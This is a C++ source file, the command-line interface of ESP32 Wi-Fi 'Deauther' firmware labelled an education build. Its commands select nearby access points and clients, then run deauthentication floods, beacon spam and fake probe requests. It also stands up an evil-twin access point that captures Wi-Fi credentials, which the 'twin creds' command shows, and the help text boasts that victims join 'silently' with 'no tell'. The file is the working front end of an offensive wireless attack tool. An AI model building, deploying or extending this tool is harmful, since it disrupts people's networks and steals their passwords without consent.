/* ESP32 Deauther (Education Build) - command interface */

#include "CLI.h"

#include "Attack.h"
#include "EvilTwin.h"
#include "Scanner.h"
#include "Targets.h"
#include "config.h"
#include "raw80211.h"
#include "utils.h"

#include <WiFi.h>

CLI cli;

namespace {
    /* Everything a command prints goes here as well, so the web dashboard
       can show the same text the serial console does. */
    String out;

    void o(const String& s) {
        Serial.print(s);
        out += s;
    }

    void ol(const String& s = "") {
        o(s);
        o("\r\n");
    }

    /* Splits a line into up to 6 whitespace-separated arguments, but keeps
       anything inside double quotes together so SSIDs with spaces work. */
    int tokenize(const String& line, String* argv, int maxArgs) {
        int  argc    = 0;
        bool inQuote = false;
        String cur;

        for (size_t i = 0; i < line.length() && argc < maxArgs; i++) {
            char c = line[i];

            if (c == '"') {
                inQuote = !inQuote;
            } else if ((c == ' ' || c == '\t') && !inQuote) {
                if (cur.length()) { argv[argc++] = cur; cur = ""; }
            } else {
                cur += c;
            }
        }
        if (cur.length() && argc < maxArgs) argv[argc++] = cur;

        return argc;
    }

    bool is(const String& a, const char* b) {
        return a.equalsIgnoreCase(b);
    }
}

void CLI::begin() {
    buffer.reserve(96);
}

void CLI::update() {
    while (Serial.available()) {
        char c = Serial.read();

        if (c == '\n' || c == '\r') {
            if (buffer.length() > 0) {
                Serial.println();
                exec(buffer);
                buffer = "";
                Serial.print("> ");
            }
        } else if (c == 8 || c == 127) {      // backspace
            if (buffer.length() > 0) {
                buffer.remove(buffer.length() - 1);
                Serial.print("\b \b");
            }
        } else if (c >= 32 && c <= 126) {
            if (buffer.length() < 90) {
                buffer += c;
                Serial.print(c);          // local echo
            }
        }
    }
}

// ===================== OUTPUT ===================== //

void CLI::printHelp() {
    ol(F("commands ------------------------------------------------------"));
    ol(F("  scan aps                 find access points (beacon scan)"));
    ol(F("  scan stations [sec]      find clients of known APs (sniffer)"));
    ol(F("  scan sniffer             raw sniffer, also counts deauth frames"));
    ol(F("  scan stop"));
    ol();
    ol(F("  aps | stations | ssids   list what has been found"));
    ol(F("  select ap  <n|all|none>  choose deauth targets"));
    ol(F("  select sta <n|all|none>"));
    ol();
    ol(F("  deauth [all]             disconnect selected targets"));
    ol(F("  deauth stop"));
    ol(F("  beacon | beacon stop     advertise the fake SSID list"));
    ol(F("  probe  | probe stop      fake clients searching for the SSIDs"));
    ol();
    ol(F("  ssid add <name> [open]   add a fake network name"));
    ol(F("  ssid random <n>          fill the list with n random names"));
    ol(F("  ssid remove <n> | clear"));
    ol();
    ol(F("  twin start <n> [deauth] [key <pw>]   evil twin of AP #n"));
    ol(F("  twin manual <ssid> <ch> [deauth] [key <pw>]"));
    ol(F("  twin demo                WPA2 twin \"" TWIN_DEMO_SSID "\" / \"" TWIN_DEMO_KEY "\""));
    ol(F("     key <pw>  = WPA2 twin (>=8 chars). Victims join SILENTLY -"));
    ol(F("                 no portal, no missing padlock, no tell."));
    ol(F("  twin creds | clear | stop"));
    ol();
    ol(F("  status                   what is running right now"));
    ol(F("  channel <1-13>           park the radio on a channel"));
    ol(F("  deauthrate <1-1000>      deauth rounds per target per second"));
    ol(F("  txpower <2-20>           dBm; lower it if the board resets on attack"));
    ol(F("  clear                    empty every list"));
    ol(F("  reboot"));
    ol(F("---------------------------------------------------------------"));
}

void CLI::printAPs() {
    if (targets.apCount() == 0) {
        ol(F("no access points - run 'scan aps'"));
        return;
    }

    ol(F("  #  S  ssid                              bssid              ch  rssi  enc"));
    ol(F("  -  -  --------------------------------  -----------------  --  ----  ------"));

    for (int i = 0; i < targets.apCount(); i++) {
        AccessPoint* a = targets.ap(i);
        char line[128];

        snprintf(line, sizeof(line), "  %-2d %s  %-32s  %s  %2u  %4d  %s",
                 i,
                 a->selected ? "*" : " ",
                 sanitizeSSID(String(a->ssid)).c_str(),
                 macToStr(a->bssid).c_str(),
                 a->channel,
                 (int)a->rssi,
                 encTypeToStr(a->enc).c_str());
        ol(String(line));
    }
}

void CLI::printStations() {
    if (targets.stationCount() == 0) {
        ol(F("no stations - run 'scan stations'"));
        return;
    }

    ol(F("  #  S  mac                connected to                      pkts  rssi"));
    ol(F("  -  -  -----------------  --------------------------------  ----  ----"));

    for (int i = 0; i < targets.stationCount(); i++) {
        Station*     s = targets.station(i);
        AccessPoint* a = targets.ap(s->ap);
        char line[136];

        snprintf(line, sizeof(line), "  %-2d %s  %s  %-32s  %4lu  %4d",
                 i,
                 s->selected ? "*" : " ",
                 macToStr(s->mac).c_str(),
                 a ? sanitizeSSID(String(a->ssid)).c_str() : "<unknown>",
                 (unsigned long)s->packets,
                 (int)s->rssi);
        ol(String(line));
    }
}

void CLI::printSSIDs() {
    if (targets.ssidCount() == 0) {
        ol(F("fake SSID list is empty - 'ssid add <name>' or 'ssid random 10'"));
        return;
    }

    for (int i = 0; i < targets.ssidCount(); i++) {
        FakeSSID* s = targets.ssid(i);
        ol("  " + String(i) + "  " + String(s->ssid) + (s->wpa2 ? "  [WPA2]" : "  [open]"));
    }
}

void CLI::printStatus() {
    ol(String(F("version   ")) + DEAUTHER_VERSION);
    ol(String(F("uptime    ")) + String(millis() / 1000) + "s");
    ol(String(F("free heap ")) + String(ESP.getFreeHeap()) + " bytes");
    ol(String(F("channel   ")) + String(raw80211::getChannel()));
    ol(String(F("injection ")) + (raw80211::injectionAvailable() ? "available" : "BLOCKED - see README"));
    ol(String(F("scan      ")) + scanner.modeStr()
       + (scanner.isScanning() ? "  (" + String(scanner.packetRate()) + " pkt/s, "
          + String(scanner.deauthRate()) + " deauth/s)" : ""));
    ol(String(F("attacks   ")) + attack.statusLine());
    ol(String(F("lists     ")) + String(targets.apCount()) + " APs, "
       + String(targets.stationCount()) + " stations, "
       + String(targets.ssidCount()) + " fake SSIDs");

    if (evilTwin.isRunning()) {
        ol(String(F("evil twin RUNNING \"")) + evilTwin.targetSSID() + "\" ["
           + evilTwin.securityStr() + "] ch "
           + String(evilTwin.targetChannel()) + ", " + String(evilTwin.clientCount())
           + " client(s), " + String(evilTwin.credCount()) + " capture(s)");
    } else {
        ol(String(F("evil twin off (")) + String(evilTwin.credCount()) + " stored capture(s))");
    }
}

// ===================== DISPATCH ===================== //

String CLI::exec(String line) {
    out = "";
    line.trim();

    if (line.length() == 0) return out;

    String argv[8];
    int    argc = tokenize(line, argv, 8);

    if (argc == 0) return out;

    const String& cmd = argv[0];

    // ---------- help ----------
    if (is(cmd, "help") || is(cmd, "?")) {
        printHelp();
    }

    // ---------- scan ----------
    else if (is(cmd, "scan")) {
        if (argc < 2 || is(argv[1], "aps"))          scanner.startAPScan();
        else if (is(argv[1], "stations") || is(argv[1], "sta")) {
            uint32_t secs = (argc >= 3) ? argv[2].toInt() : (DEFAULT_SCAN_TIME_MS / 1000);
            scanner.startStationScan(secs * 1000, true);
        }
        else if (is(argv[1], "sniffer"))             scanner.startSniffer(0, true);
        else if (is(argv[1], "stop"))                scanner.stop();
        else ol(F("usage: scan aps | stations [sec] | sniffer | stop"));
    }

    // ---------- lists ----------
    else if (is(cmd, "aps"))      printAPs();
    else if (is(cmd, "stations") || is(cmd, "sta")) printStations();
    else if (is(cmd, "ssids"))    printSSIDs();
    else if (is(cmd, "status"))   printStatus();

    // ---------- selection ----------
    else if (is(cmd, "select")) {
        if (argc < 3) {
            ol(F("usage: select ap|sta <n|all|none>"));
        } else {
            bool isAP = is(argv[1], "ap");

            if (is(argv[2], "all")) {
                if (isAP) targets.selectAllAPs(true); else targets.selectAllStations(true);
                ol(F("selected all"));
            } else if (is(argv[2], "none")) {
                if (isAP) targets.selectAllAPs(false); else targets.selectAllStations(false);
                ol(F("selection cleared"));
            } else {
                int n = argv[2].toInt();

                if (isAP) {
                    AccessPoint* a = targets.ap(n);
                    if (!a) ol(F("no such AP"));
                    else { a->selected = !a->selected; ol("AP " + String(n) + (a->selected ? " selected" : " deselected")); }
                } else {
                    Station* s = targets.station(n);
                    if (!s) ol(F("no such station"));
                    else { s->selected = !s->selected; ol("station " + String(n) + (s->selected ? " selected" : " deselected")); }
                }
            }
        }
    }

    // ---------- attacks ----------
    else if (is(cmd, "deauth")) {
        if (argc >= 2 && is(argv[1], "stop"))      attack.stopDeauth();
        else if (argc >= 2 && is(argv[1], "all"))  attack.startDeauth(true);
        else                                       attack.startDeauth(false);
    }
    else if (is(cmd, "beacon")) {
        if (argc >= 2 && is(argv[1], "stop")) attack.stopBeacon();
        else                                  attack.startBeacon();
    }
    else if (is(cmd, "probe")) {
        if (argc >= 2 && is(argv[1], "stop")) attack.stopProbe();
        else                                  attack.startProbe();
    }
    else if (is(cmd, "stop")) {
        attack.stopAll();
        scanner.stop();
        evilTwin.stop();
        ol(F("everything stopped"));
    }

    // ---------- fake SSIDs ----------
    else if (is(cmd, "ssid")) {
        if (argc < 2) {
            ol(F("usage: ssid add <name> [open] | random <n> | remove <n> | clear"));
        } else if (is(argv[1], "add") && argc >= 3) {
            bool wpa2 = !(argc >= 4 && is(argv[3], "open"));
            ol(targets.addSSID(argv[2].c_str(), wpa2) ? "added \"" + argv[2] + "\"" : "SSID list full");
        } else if (is(argv[1], "clone")) {
            /*
               Copies the selected real SSIDs into the beacon list, skipping
               names already present so repeated clicks cannot fill the list
               with duplicates of one network.

               Read the note below before using this: it makes names appear,
               it does not make a network anyone can join.
             */
            int n = 0, dup = 0;

            for (int i = 0; i < targets.apCount(); i++) {
                AccessPoint* a = targets.ap(i);

                if (!a->selected || strlen(a->ssid) == 0) continue;

                bool exists = false;

                for (int j = 0; j < targets.ssidCount(); j++) {
                    if (strcmp(targets.ssid(j)->ssid, a->ssid) == 0) { exists = true; break; }
                }

                if (exists) { dup++; continue; }
                if (targets.addSSID(a->ssid, a->enc != 0)) n++;
            }

            if (n == 0 && dup == 0) {
                ol(F("nothing selected - use 'select ap <n>' first"));
            } else {
                ol("cloned " + String(n) + " name(s)"
                   + (dup ? ", skipped " + String(dup) + " already in the list" : ""));
                ol(F("NOTE: this is beacon spam - it only makes the NAME appear in scans."));
                ol(F("      There is no network behind it, so anyone who tries to connect"));
                ol(F("      lands on the real AP. To actually capture a password you need"));
                ol(F("      'twin start <n>', which stands up a real AP with a portal."));
            }
        } else if (is(argv[1], "random") && argc >= 3) {
            targets.randomSSIDs(argv[2].toInt(), true);
            ol("generated " + String(targets.ssidCount()) + " random SSIDs");
        } else if (is(argv[1], "remove") && argc >= 3) {
            ol(targets.removeSSID(argv[2].toInt()) ? "removed" : "no such entry");
        } else if (is(argv[1], "clear")) {
            targets.clearSSIDs();
            ol(F("SSID list cleared"));
        } else {
            ol(F("usage: ssid add <name> [open] | random <n> | remove <n> | clear"));
        }
    }

    // ---------- evil twin ----------
    else if (is(cmd, "twin") || is(cmd, "eviltwin")) {
        if (argc < 2) {
            ol(F("usage: twin start <n> [deauth] [key <pw>] | manual <ssid> <ch> [deauth] [key <pw>]"));
            ol(F("       twin demo | creds | clear | stop"));
        } else if (is(argv[1], "demo")) {
            /* Self-contained WPA2 twin - no real network needed. Shows that
               a twin holding the right key is indistinguishable from the
               real AP: clients join silently, no portal, no missing padlock. */
            ol(F("starting a WPA2 twin \"" TWIN_DEMO_SSID "\" with key \"" TWIN_DEMO_KEY "\""));
            evilTwin.startManual(TWIN_DEMO_SSID, 1, false, TWIN_DEMO_KEY);
        } else if (is(argv[1], "start") && argc >= 3) {
            bool  withDeauth = false;
            const char* key  = nullptr;
            String keyBuf;

            for (int i = 3; i < argc; i++) {
                if (is(argv[i], "deauth")) withDeauth = true;
                else if (is(argv[i], "key") && i + 1 < argc) keyBuf = argv[++i];
            }
            if (keyBuf.length()) key = keyBuf.c_str();   // taken after the loop: reassigning keyBuf would dangle it

            evilTwin.start(argv[2].toInt(), withDeauth, key);
        } else if (is(argv[1], "manual") && argc >= 4) {
            bool  withDeauth = false;
            const char* key  = nullptr;
            String keyBuf;

            for (int i = 4; i < argc; i++) {
                if (is(argv[i], "deauth")) withDeauth = true;
                else if (is(argv[i], "key") && i + 1 < argc) keyBuf = argv[++i];
            }
            if (keyBuf.length()) key = keyBuf.c_str();

            if (withDeauth) {
                ol(F("note: paired deauth needs the real AP's BSSID, which a manual"));
                ol(F("      twin does not have. Use 'twin start <n>' for that."));
            }
            evilTwin.startManual(argv[2].c_str(), argv[3].toInt(), withDeauth, key);
        } else if (is(argv[1], "stop")) {
            evilTwin.stop();
        } else if (is(argv[1], "creds")) {
            evilTwin.printCreds();
        } else if (is(argv[1], "clear")) {
            evilTwin.clearCreds();
        } else {
            ol(F("usage: twin start <n> [deauth] [key <pw>] | manual <ssid> <ch> [deauth] [key <pw>]"));
            ol(F("       twin demo | creds | clear | stop"));
        }
    }

    // ---------- misc ----------
    else if (is(cmd, "channel")) {
        if (argc < 2) {
            ol("channel " + String(raw80211::getChannel()));
        } else {
            raw80211::setChannel(argv[1].toInt(), true);
            ol("channel set to " + String(raw80211::getChannel()));
        }
    }
    else if (is(cmd, "deauthrate")) {
        if (argc < 2) {
            ol("deauth rate " + String(attack.getDeauthRate()) + " frames/target/s");
        } else {
            attack.setDeauthRate(argv[1].toInt());
            ol("deauth rate set to " + String(attack.getDeauthRate()) + " frames/target/s");
            ol(F("(each round puts 2 frames on the air for a broadcast target, 4 for a named station)"));
        }
    }
    else if (is(cmd, "txpower")) {
        if (argc < 2) {
            ol("tx power " + String(raw80211::getTxPower(), 1) + " dBm");
        } else {
            raw80211::setTxPower(argv[1].toFloat());
            ol("tx power set to " + String(raw80211::getTxPower(), 1) + " dBm");
            ol(F("(lower this to 14 or less if the board resets when an attack starts)"));
        }
    }
    else if (is(cmd, "clear")) {
        targets.clearAll();
        ol(F("all lists cleared"));
    }
    else if (is(cmd, "reboot") || is(cmd, "restart")) {
        ol(F("rebooting..."));
        Serial.flush();
        ESP.restart();
    }
    else {
        ol("unknown command: " + cmd + "  (try 'help')");
    }

    return out;
}
